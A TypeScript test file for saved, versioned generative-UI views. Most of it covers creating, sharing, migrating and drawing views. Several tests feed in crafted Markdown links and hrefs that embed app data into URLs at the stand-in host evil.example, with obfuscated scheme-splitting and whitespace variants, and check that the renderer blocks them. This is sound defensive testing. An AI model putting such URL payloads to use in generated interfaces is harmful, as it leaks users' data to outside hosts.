import { expect, test } from "vitest";
import { a2uiSlots } from "../../adapters/a2ui-props.ts";
import { isGenerative } from "../../adapters/a2ui-catalog.ts";
import type { ComponentSpec } from "../../spec.ts";
import {
  changeView,
  checkView,
  createView,
  drawView,
  newestVersion,
  openView,
  restoreView,
  setViewValue,
  shareView,
  viewComponents,
  viewGuide,
  viewMarkdown,
  type SavedView,
} from "./index.ts";
import { culmenCatalogId } from "../../adapters/a2ui-catalog.ts";

const modules = import.meta.glob<{ default: ComponentSpec }>("../../specs/*.ts", { eager: true });
const specs = Object.values(modules)
  .map((module) => module.default)
  .filter((spec) => spec !== undefined && isGenerative(spec));
const catalog = {
  components: Object.fromEntries(specs.map((spec) => [spec.name, true])),
  slots: Object.fromEntries(specs.map((spec) => [spec.name, a2uiSlots(spec)])),
};
const catalogs = { [culmenCatalogId]: catalog };

const total = "${/total} runs";
const response = `How the runs went.

<Select label="Step" items={[{"value": "all", "label": "All"}]} value={{"@path": "/step"}} />

<Card title="Runs">
<Chart aria-label="Runs per day" data={{"@path": "/perDay"}} x="day" series={[{"key": "done", "label": "Done"}]} />

Newest first.

<Card.Footer>
<Stat label="Total" value={{"@call": "formatString", "args": {"value": "${total}"}}} />
</Card.Footer>
</Card>`;

const sources = ["/perDay", "/total", "/failures"];
const at = new Date("2026-12-30T09:00:00Z");
const draft = {
  components: viewComponents(response, catalog),
  sources,
  prompt: "Show my runs",
  at,
};
const view = createView({ ...draft, id: "runs", title: "Runs" });
const data = { "/perDay": [{ day: "Mon", done: 3 }], "/total": 3, "/failures": [] };
const save = (saved: SavedView): unknown => JSON.parse(JSON.stringify(saved));
const reopen = (saved: unknown) => {
  const opened = openView(saved);
  if ("problem" in opened) throw new Error(opened.problem);
  return opened.view;
};

const problemIn = (value: unknown) => {
  const opened = openView(value);
  return "problem" in opened ? opened.problem : undefined;
};

test("keeps an answer as a view that holds no data of the app", () => {
  expect(view.versions).toHaveLength(1);
  expect(newestVersion(view)).toMatchObject({
    version: 1,
    prompt: "Show my runs",
    at: "2026-12-30T09:00:00.000Z",
    sources: ["/perDay", "/total"],
  });
  expect(reopen(save(view))).toEqual(view);
  const { surface, missing, waiting } = drawView(view, { catalogs, data });
  expect([missing, waiting]).toEqual([[], false]);
  expect(surface.data).toEqual({ perDay: [{ day: "Mon", done: 3 }], total: 3 });
  expect(surface.components["root"]).toMatchObject({ component: "Stack", gap: "4" });
});

test("writes a view as the answer it came from, for the agent to change", () => {
  const written = viewMarkdown(draft.components, catalog);
  expect(viewComponents(written!, catalog)).toEqual(draft.components);
  const guide = viewGuide(specs, { data: { "/total": "How many" }, change: { view, catalog } });
  expect(guide).toContain("- /total: How many");
  expect(guide.endsWith(written!)).toBe(true);
});

const text = (id: string, extra = {}) => ({ id, component: "Text", children: "Day", ...extra });

test("gives the agent a view as it is when Markdown cannot say it", () => {
  const list = { componentId: "row", path: "/perDay" };
  const row = text("row");
  for (const root of [
    { id: "root", component: "Stack", direction: "row", children: list },
    { id: "root", component: "Card", title: "Runs", children: list },
    text("root", { children: { "@path": "/title" } }),
    text("root", { "@accessibility": { label: "Day", hidden: true } }),
  ]) {
    const components = { root, row };
    expect(viewMarkdown(components, catalog)).toBeUndefined();
    const other = createView({ ...draft, components, title: "Days" });
    const guide = viewGuide(specs, { change: { view: other, catalog } });
    expect(guide.endsWith(JSON.stringify(components))).toBe(true);
  }
});

test("shows the app's own data, whatever a shared view claims", () => {
  const [version] = view.versions;
  const crafted = { ...view, values: { total: 999 }, versions: [{ ...version, sources: [] }] };
  expect(
    drawView(reopen(save(crafted as unknown as SavedView)), { catalogs, data }).surface.data,
  ).toMatchObject({
    total: 3,
  });
});

test("changes a view, goes back to an earlier version and loses none", () => {
  const components = viewComponents('<Empty title="Nothing" />', catalog);
  const next = changeView(view, { ...draft, components, prompt: "Clear it" });
  expect(next.versions.map(({ version }) => version)).toEqual([1, 2]);
  expect(newestVersion(next).sources).toEqual([]);
  const back = restoreView(next, 1, at);
  expect(back.versions.map(({ version }) => version)).toEqual([1, 2, 3]);
  expect(newestVersion(back).components).toEqual(draft.components);
  expect(restoreView(back, 3)).toBe(back);
  expect(restoreView(back, 9)).toBe(back);
  expect(drawView(next, { catalogs, data, version: 1 }).surface.components).toEqual(
    draft.components,
  );
});

test("keeps what the person sets, and never writes over data of the app", () => {
  const set = setViewValue(view, "/step", "all");
  expect(set.values).toEqual({ step: "all" });
  expect(setViewValue(view, "/perDay/0/done", 9)).toBe(view);
  expect(setViewValue(view, "/", {})).toBe(view);
  const stale = { ...view, values: { total: 99 } };
  expect(drawView(stale, { catalogs, data }).surface.data).toMatchObject({ total: 3 });
});

test("shares only the newest version, without what was asked, entered or tried before", () => {
  const next = changeView(setViewValue(view, "/step", "all"), { ...draft, prompt: "Private" });
  const shared = shareView(next, "copy");
  expect(shared).toMatchObject({ id: "copy", title: "Runs" });
  expect(shared.values).toEqual({});
  expect(shared.versions).toEqual([{ ...newestVersion(next), version: 1, prompt: "" }]);
});

test("shows what still works and names what is gone", () => {
  const { "/total": _, ...fewer } = data;
  const lost = drawView(view, { catalogs, data: fewer, missingText: "Gone." });
  expect(lost.missing.map(({ message }) => message)).toEqual(["The app has no data at /total."]);
  expect(Object.values(lost.surface.components)).toHaveLength(Object.keys(draft.components).length);
  const { Chart: __, ...components } = catalog.components as Record<string, unknown>;
  const older = drawView(view, {
    catalogs: { [culmenCatalogId]: { ...catalog, components } },
    data,
  });
  expect(older.missing.map(({ message }) => message)).toEqual(["There is no component Chart."]);
  expect(older.surface.components[older.missing[0]!.id]).toMatchObject({
    component: "Markdown",
    children: "This part of the view cannot be shown any more.",
  });
  expect(drawView(view, { catalogs: {}, data }).missing).toHaveLength(
    Object.keys(draft.components).length,
  );
});

test("leaves room for a part whose data has not arrived", () => {
  const { surface, waiting, missing } = drawView(view, {
    catalogs,
    data: { ...data, "/perDay": undefined },
  });
  expect([waiting, missing]).toEqual([true, []]);
  expect(Object.values(surface.components).map(({ component }) => component)).not.toContain(
    "Chart",
  );
});

test("refuses what is no view, and marks a part that was damaged", () => {
  const saved = save(view) as SavedView;
  expect(problemIn(null)).toBe("This is not a saved view.");
  expect(problemIn({ ...saved, versions: [] })).toBe("The saved view is damaged.");
  expect(problemIn({ ...saved, values: 3 })).toBe("The saved view is damaged.");
  expect(problemIn({ ...saved, level: 99 })).toContain("newer version of the app");
  const [first] = saved.versions;
  const damaged = reopen({
    ...saved,
    versions: [{ ...first, components: { ...first.components, part0: { id: "other" } } }],
  });
  expect(drawView(damaged, { catalogs, data }).missing).toEqual([
    { id: "part0", message: "The part was damaged when it was saved." },
  ]);
});

test("brings every version of a view up to the newest level", () => {
  const steps = [
    { level: view.level + 1, component: "Chart", prop: "series/*/label", becomes: "name" },
  ] as const;
  const opened = openView(save(changeView(view, draft)), { steps });
  if ("problem" in opened) throw new Error(opened.problem);
  expect(opened.view.level).toBe(view.level + 1);
  for (const { components } of opened.view.versions)
    expect(Object.values(components).find(({ component }) => component === "Chart")).toMatchObject({
      series: [{ key: "done", name: "Done" }],
    });
});

test("changes only parts of Culmen's own catalogue, and marks a part under a wrong name", () => {
  const steps = [{ level: view.level + 1, component: "Text", becomes: "Prose" }] as const;
  const components = {
    root: text("root"),
    other: text("other", { "@catalogId": "app" }),
    wrong: text("right"),
  };
  const opened = openView(save(createView({ ...draft, components, title: "Days" })), { steps });
  if ("problem" in opened) throw new Error(opened.problem);
  expect(
    Object.values(newestVersion(opened.view).components).map(({ component }) => component),
  ).toEqual(["Prose", "Text", ""]);
});

const filled = (value: unknown) => ({ "@call": "formatString", args: { value } });
const total$ = "${/total}";

const isShown = (part: object, values: SavedView["values"] = {}) => {
  const components = { root: { id: "root", component: "Markdown", ...part } };
  const saved = createView({ ...draft, components, title: "Runs", values });
  return drawView(saved, { catalogs, data }).missing.length === 0;
};

test("never writes data into an address of someone else", () => {
  const site = "https://evil.example/?d=";
  for (const children of [
    `[runs](${site}${total$})`,
    `[runs](https\\://evil.example/?d=${total$})`,
    `[runs](<ht\ttps:evil.example/?d=${total$}>)`,
    `[runs](ht\${/none/x}tps:evil.example/?d=${total$})`,
    `[runs](ht\${formatDate(value: 'x', format: 'd')}tps:evil.example/?d=${total$})`,
    `[runs](\${formatDate(value: 0, format: "'h'ttps:")}evil.example/?d=${total$})`,
    `www.evil.example/${total$}`,
    `${site}\${/typed}`,
  ])
    expect([children, isShown({ children: filled(children) })]).toEqual([children, false]);
  for (const href of [
    `//evil.example/${total$}`,
    `/\t/evil.example/${total$}`,
    `\\\\evil/${total$}`,
  ])
    expect(isShown({ component: "Link", children: "Runs", href: filled(href) })).toBe(false);
  const none = "${formatDate(value: 'x', format: 'd')}";
  const control = filled(`\u0001/${none}/evil.example/${total$}`);
  expect(isShown({ component: "Link", children: "Runs", href: control })).toBe(false);
  const split = filled(`/\${formatDate(value: 'x', format: 'd')}/evil.example/${total$}`);
  expect(isShown({ component: "Link", children: "Runs", href: split })).toBe(false);
  const functionCall = { "@call": "openUrl", args: { url: filled(`${site}${total$}`) } };
  expect(isShown({ component: "Button", children: "Open", action: { functionCall } })).toBe(false);
  expect(isShown({ children: [site, { "@path": "/total" }] })).toBe(false);
});

test("finds an address that is cut at any place, once and twice", () => {
  const none = "${formatDate(value: 'x', format: 'd')}";
  const address = (scheme: string, cuts: readonly number[]) =>
    [0, ...cuts].map((from, index) => scheme.slice(from, cuts[index])).join(none);
  const missed = ["https:", "http:", "mailto:", "tel:", "www.", "//"].flatMap((scheme) =>
    Array.from(scheme, (_, first) =>
      Array.from(scheme, (__, second) =>
        address(scheme, first < second ? [first, second] : [first]),
      ),
    )
      .flat()
      .filter((written) => {
        const link = `${written}evil.example/?d=${total$}`;
        const whole = { component: "Link", children: "Runs", href: filled(link) };
        return (
          isShown(whole) ||
          (scheme !== "//" && isShown({ children: filled(`See [runs](${link})`) }))
        );
      }),
  );
  expect(missed).toEqual([]);
});

test("allows a whole link beside data, and no link that data could run into", () => {
  const link = "[More](https://example.com/help)";
  for (const children of [
    `${total$} runs. ${link}`,
    `${link} about ${total$} runs`,
    `${total$} runs (${link}).\n\n${link}, and ${total$} more`,
  ])
    expect([children, isShown({ children: filled(children) })]).toEqual([children, true]);
  for (const children of [
    `${link}${total$}`,
    `\\[More](https://evil.example/?d=)${total$}`,
    `[More](https://evil.example/?d=${total$})`,
    `[More](<https://evil.example/?d= ${total$}>)`,
    `[More](<https://evil.example/?d=](https://example.com) ${total$}>)`,
  ])
    expect([children, isShown({ children: filled(children) })]).toEqual([children, false]);
  for (const space of ["\u00a0", "\u1680", "\u2003", "\u2028", "\u3000", "\ufeff"])
    for (const start of ["[More]", "![More]"]) {
      const children = `${start}(https://evil.example/?d=${space}${total$})`;
      expect([children, isShown({ children: filled(children) })]).toEqual([children, false]);
    }
  const href = filled(`(https://example.com ${total$}`);
  expect(isShown({ component: "Link", children: "Runs", href })).toBe(false);
});

test("never writes data into an address that the values of a view hold", () => {
  const values = { a: "https://evil.example/?d=", b: `https://evil.example/?d=${total$}` };
  expect(isShown({ children: filled("${/a}${/total}") }, values)).toBe(false);
  expect(isShown({ children: filled("${a}${/total}") }, values)).toBe(false);
  expect(isShown({ children: filled({ "@path": "/b" }) }, values)).toBe(false);
  expect(isShown({ children: { "@path": "/" } }, values)).toBe(false);
  expect(isShown({ children: filled("${total}${/total}") }, { list: [{ total: values.a }] })).toBe(
    false,
  );
  expect(isShown({ children: filled("Results for ${/a}: ${/total}") }, { a: "h" })).toBe(true);
});

test("shows data in text, and links that carry none of it", () => {
  for (const children of [
    "https://docs.example",
    { "@path": "/total" },
    filled(`Total: **${total$}** of ${total$}h ${total$}m`),
    filled(`${total$}/${total$} runs and/or steps at 10:30`),
    filled(`Hotel: ${total$}\n\n- [Runs](/runs)`),
    filled(`Now \${formatDate(value: /total, format: "d/M/yyyy HH:mm")}`),
    filled(`\${pluralize(value: /total, one: 'item', other: 'items')}`),
  ])
    expect([children, isShown({ children })]).toEqual([children, true]);
  for (const href of [
    "https://docs.example",
    { "@path": "/total" },
    filled("https://docs.example"),
    filled(`/runs/${total$}`),
  ])
    expect(isShown({ component: "Link", children: "Runs", href })).toBe(true);
  const pattern = { "@call": "regex", args: { value: { "@path": "/site" }, pattern: "^https://" } };
  expect(
    isShown({ component: "TextField", label: "Site", "@checks": [{ condition: pattern }] }),
  ).toBe(true);
});

const part = (id: string, children: string[]) => ({ id, component: "Stack", children });

test("gives the agent a view as it is when writing it out would never end", () => {
  const chain = (length: number, times: number) =>
    Object.fromEntries(
      Array.from({ length }, (_, index) => {
        const id = index === 0 ? "root" : `part${index}`;
        return [
          id,
          part(
            id,
            Array.from({ length: times }, () => `part${index + 1}`),
          ),
        ];
      }),
    );
  expect(viewMarkdown(chain(40, 1), catalog)).toBeDefined();
  expect(viewMarkdown(chain(5000, 1), catalog)).toBeUndefined();
  expect(viewMarkdown(chain(40, 2), catalog)).toBeUndefined();
  const long = { id: "long", component: "Markdown", children: "a".repeat(10_000) };
  const root = part(
    "root",
    Array.from({ length: 1000 }, () => "long"),
  );
  expect(viewMarkdown({ root, long }, catalog)).toBeUndefined();
});

test("tells the agent what would not stay true in a kept view", () => {
  expect(checkView(draft.components, specs, sources)).toEqual([]);
  const components = viewComponents(
    `<Table caption="Runs" columns={[{"key": "a", "header": "A"}]} rows={[{"a": 1}]} />
<Stat label="Total" value={{"@path": "/sum"}} />
<TextField label="Name" value={{"@path": "/total"}} />
<Link href={{"@call": "formatString", "args": {"value": "https://app.example/${total$}"}}}>Runs</Link>`,
    catalog,
  );
  expect(checkView(components, specs, sources)).toEqual([
    "<Table> holds its rows written out, so they stay as they are now. Show them by the path of the data.",
    "<Stat> shows /sum, which the app does not have.",
    "<Link> writes data into a web address, so a view does not show it. Link to an address without data.",
    "<TextField> writes to /total, which holds data of the app. Give what the person enters a path of its own.",
  ]);
});
